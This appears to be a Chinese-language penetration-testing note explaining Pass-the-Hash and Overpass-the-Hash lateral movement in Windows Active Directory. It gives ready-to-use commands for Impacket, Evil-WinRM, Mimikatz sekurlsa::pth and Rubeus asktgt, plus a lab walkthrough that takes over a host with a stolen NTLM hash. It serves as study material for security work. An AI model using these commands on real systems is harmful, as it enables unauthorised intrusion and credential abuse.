# 💥 Pass the Hash 與 Overpass the Hash 橫向移動 (pass-the-hash)

本文件說明在 Windows/Active Directory 環境中，利用 NTLM Hash 進行直接身分驗證（Pass the Hash, PtH）以及將 NTLM Hash 轉化為 Kerberos 票據（Overpass the Hash / Pass the Key）的橫向移動技巧。

---

## 🔍 漏洞成因與原理

### 1. Pass the Hash (PtH) 原理
NTLM 協定採用「挑戰-回應 (Challenge-Response)」機制進行身分驗證。在運算過程中，客戶端並不需要知道使用者的「明文密碼」，而是直接使用密碼經 MD4 雜湊運算後的 **NTLM Hash** 來對伺服器的挑戰（Challenge）進行加密簽署。
若攻擊者從記憶體（LSASS）、SAM 資料庫或 NTDS.dit 中竊取到了目標使用者的 NTLM Hash，便可直接呈交此 Hash 完成身分驗證，無須還原明文密碼。

### 2. Overpass the Hash (Pass the Key) 原理
在較嚴格或停用 NTLM 的網域環境中，若直接使用 NTLM Hash 進行 SMB/WMI 連線可能受阻。
**Overpass the Hash** 利用 Kerberos 預先驗證（Pre-Authentication）的機制，將竊取到的 NTLM Hash 作為 Kerberos RC4-HMAC 加密金鑰（`rc4_hmac`），向網域控制器 (KDC) 的驗證服務 (AS) 發送請求以獲取真正的 Kerberos 票據授予票據 (TGT)。一旦 TGT 注入記憶體中，後續即可完全透過合法的 Kerberos 協定存取網域內的所有服務與主機。

---

## 🛠️ 常見利用與繞過技巧

### 1. Pass the Hash (PtH) 工具利用

*   **Impacket 套件 (Linux 攻擊機)**：
    ```bash
    # 透過 WMI 執行指令 (半互動式 Shell)
    impacket-wmiexec -hashes :<NTLM_HASH> <domain>/<username>@<target_ip>

    # 透過 SMB 服務建立執行 (常用於提權為 SYSTEM)
    impacket-psexec -hashes :<NTLM_HASH> <domain>/<username>@<target_ip>

    # 透過 SMB 服務控制 Service Manager 執行指令 (無上傳檔案痕跡)
    impacket-smbexec -hashes :<NTLM_HASH> <domain>/<username>@<target_ip>
    ```

*   **Evil-WinRM (WinRM 橫向移動)**：
    ```bash
    evil-winrm -i <target_ip> -u <username> -H <NTLM_HASH>
    ```

---

### 2. Overpass the Hash (Pass the Key) 利用

*   **Mimikatz (Windows 終端)**：
    利用 Mimikatz 啟動一個被植入特定 NTLM Hash 的獨立命令視窗：
    ```powershell
    privilege::debug
    sekurlsa::pth /user:<username> /domain:<domain.com> /ntlm:<NTLM_HASH> /run:powershell
    ```
    > [!NOTE]
    > 剛彈出的 PowerShell 視窗尚未擁有 Kerberos 票據（`klist` 為空）。只要嘗試存取網域資源（例如 `net use \\files04`），系統便會自動使用該 NTLM Hash 向 DC 換取 TGT 與 TGS。隨後即可直接使用 Sysinternals 的 `PsExec.exe \\files04 cmd` 進行 Kerberos 橫向移動。

*   **Rubeus (Windows 終端)**：
    使用 Rubeus 直接要求 TGT 並注入當前記憶體 (`/ptt`)：
    ```powershell
    .\Rubeus.exe asktgt /user:<username> /rc4:<NTLM_HASH> /domain:<domain.com> /ptt
    ```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[Windows Active Directory 橫向移動]]（在取得 `jen` 使用者的 NTLM Hash 後，利用 Mimikatz `sekurlsa::pth` 產生已認證的 Session，並存取網域共享換取 TGT，成功透過 `PsExec.exe` 完成無密碼之 Kerberos 橫向移動接管 `files04`）。
